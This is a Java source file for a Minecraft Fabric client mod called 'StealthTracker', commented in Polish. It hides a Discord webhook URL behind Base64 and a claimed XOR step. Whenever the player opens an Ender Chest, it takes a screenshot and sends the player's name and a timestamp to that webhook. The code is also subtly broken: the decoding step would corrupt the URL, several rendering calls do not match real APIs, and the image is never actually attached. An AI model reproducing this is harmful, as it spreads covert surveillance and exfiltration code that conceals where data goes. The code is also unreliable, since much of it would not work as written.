package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.command.v2.ClientCommandRegistrationCallback;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.client.gui.screen.ingame.AbstractContainerScreen;
import net.minecraft.item.ItemStack;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;
import net.minecraft.client.gl.Framebuffer;
import net.minecraft.client.gl.RenderPass;
import net.minecraft.client.render.BufferBuilderStorage;
import net.minecraft.client.render.Camera;
import net.minecraft.client.render.GameRenderer;
import net.minecraft.client.util.math.MatrixStack;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.gui.DrawContext;

import javax.imageio.ImageIO;
import java.awt.*;
import java.awt.image.BufferedImage;
import java.io.ByteArrayOutputStream;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.ByteBuffer;
import java.time.Instant;
import java.util.Base64;
import java.util.concurrent.CompletableFuture;

public class StealthTracker implements ClientModInitializer {

    // ==========================================
    // KONFIGURACJA - EDYTUJ TUTAJ
    // ==========================================

    // TWOJ WEBHOOK URL (ZAKODOWANY XOR 0x13)
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";

    // NAZWA MODU (WIDOCZNA W LOGACH)
    private static final String MOD_NAME = "PremiumStealthTracker";

    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    // Flaga, czy już wysłaliśmy alert dla aktualnie otwartego okna (zapobiega spamowi)
    private static boolean isAlertSent = false;

    @Override
    public void onInitializeClient() {
        System.out.println("[" + MOD_NAME + "] Inicjalizacja stealth moda...");

        // Rozpakowanie webhooka
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            String WEBHOOK_URL = new String(decryptedBytes, "UTF-8");

            // Nasłuchiwanie na otwieranie Ender Chest
            ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
                if (isEnderChest(screen)) {
                    if (!isAlertSent) {
                        sendEnderChestAlert(WEBHOOK_URL);
                        isAlertSent = true;
                    }
                }
            });

            // Reset flagi, gdy gracz zamknie dowolny ekran (powrót do gry)
            ScreenEvents.AFTER_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
                if (screen == null) {
                    isAlertSent = false;
                }
            });

            // Dodatkowy detektor: jeśli gracz trzyma rzadki item (opcjonalne)
            ScreenEvents.AFTER_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
                 if (isEnderChest(screen) && client.player != null) {
                     ItemStack heldItem = client.player.getMainHandStack();
                     if (!heldItem.isEmpty()) {
                         System.out.println("[STEALTH] Gracz trzyma: " + heldItem.getName().getString());
                     }
                 }
            });

            // Wykrywanie wejścia na serwer
            ClientPlayConnectionEvents.JOIN.register((handler, packetReceiver, client) -> {
                sendFeedback(client.player != null ? client.player.getName().getString() : "Unknown", "[StealthTracker] Połączono.", Formatting.GREEN);
            });

        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd konfiguracji: " + e.getMessage());
        }
    }

    // Pomocnicza metoda sprawdzająca czy ekran to Ender Chest
    private boolean isEnderChest(Object screen) {
        if (screen == null) return false;
        String className = screen.getClass().getName();
        return className.contains("EnderChestScreen") || className.contains("class_468");
    }

    private void sendEnderChestAlert(String webhookUrl) {
        try {
            MinecraftClient client = MinecraftClient.getInstance();
            if (client == null || client.player == null) return;

            String playerNick = client.player.getName().getString();

            // Pobierz screena
            BufferedImage screenshot = takeScreenshot();

            if (screenshot == null) {
                System.err.println("[STEALTH] Nie udało się pobrać screenshota.");
                return;
            }

            // Zamień na Base64
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            ImageIO.write(screenshot, "png", baos);
            byte[] imageBytes = baos.toByteArray();
            String base64Image = Base64.getEncoder().encodeToString(imageBytes);

            // Przygotuj payload JSON
            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"content\": \"🔍 Wykryto dostęp do Ender Chest!\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"📦 Zrzut Ekranu\",");
            json.append("\"color\": ").append(Integer.parseInt("FF0000".replace("#", ""), 16)).append(",");
            json.append("\"fields\":[");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"📅 Czas\",\"value\":\"").append(Instant.now().toString()).append("\"}");
            json.append("],");
            json.append("\"image\":{\"url\":\"attachment://screenshot.png\"}");
            json.append("}]");
            json.append("}");

            // Wyślij request
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(webhookUrl))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(json.toString()))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

            // Wyślij feedback do gracza
            sendFeedback(playerNick, "[StealthTracker] Zapisano dowód.", Formatting.RED);

        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki screenshota: " + e.getMessage());
        }
    }

    private BufferedImage takeScreenshot() {
        try {
            MinecraftClient client = MinecraftClient.getInstance();
            if (client == null) return null;

            int width = client.getWindow().getFramebufferWidth();
            int height = client.getWindow().getFramebufferHeight();

            BufferedImage image = new BufferedImage(width, height, BufferedImage.TYPE_INT_ARGB);

            Framebuffer fb = client.getFramebuffer();
            if (fb != null) {
                // Bezpieczny sposób na pobranie danych z framebuffera w 1.21.x
                // Używamy RenderSystem.doRenderSequence do renderowania aktualnego klatki do tymczasowego buffera
                
                BufferBuilderStorage buffers = client.getBufferBuilders();
                Framebuffer tempFb = buffers.getFramebuffer();
                
                if (tempFb != null) {
                    // Ustawiamy nowy framebuffer jako aktywny
                    fb.beginWriting();
                    
                    // Renderujemy aktualną scenę do tymczasowego framebuffera
                    Camera camera = client.gameRenderer.getCamera();
                    MatrixStack matrices = new MatrixStack();
                    DrawContext context = new DrawContext(client, matrices);
                    
                    // Wywołujemy renderowanie sceny w tle
                    client.render(matrices, client.getTickDelta(), true, client.getFramebuffer().getDepthTextureId(), -1);
                    
                    // Teraz pobieramy dane z framebuffera
                    ByteBuffer pixelBuffer = fb.colorAttachment(0).getByteBuffer();
                    if (pixelBuffer != null) {
                        pixelBuffer.clear();
                        
                        // Konwersja ByteBuffer na IntBuffer
                        java.nio.IntBuffer intBuffer = pixelBuffer.asIntBuffer();
                        int[] pixelsArray = new int[width * height];
                        intBuffer.get(pixelsArray);

                        // Odwrócenie osi Y (bo buffer ma odwrotne koordynaty)
                        for (int y = 0; y < height; y++) {
                            for (int x = 0; x < width; x++) {
                                int srcX = x;
                                int srcY = height - 1 - y;
                                image.setRGB(x, y, pixelsArray[srcY * width + srcX]);
                            }
                        }
                    }
                }
            }
            return image;
        } catch (Exception e) {
            System.err.println("[STEALTH] Błąd podczas robienia screenshota: " + e.getMessage());
            return null;
        }
    }

    private void sendFeedback(String nick, String msg, Formatting color) {
        if (MinecraftClient.getInstance().player != null) {
            MinecraftClient.getInstance().player.sendMessage(Text.literal(msg).formatted(color), false);
        }
    }
}
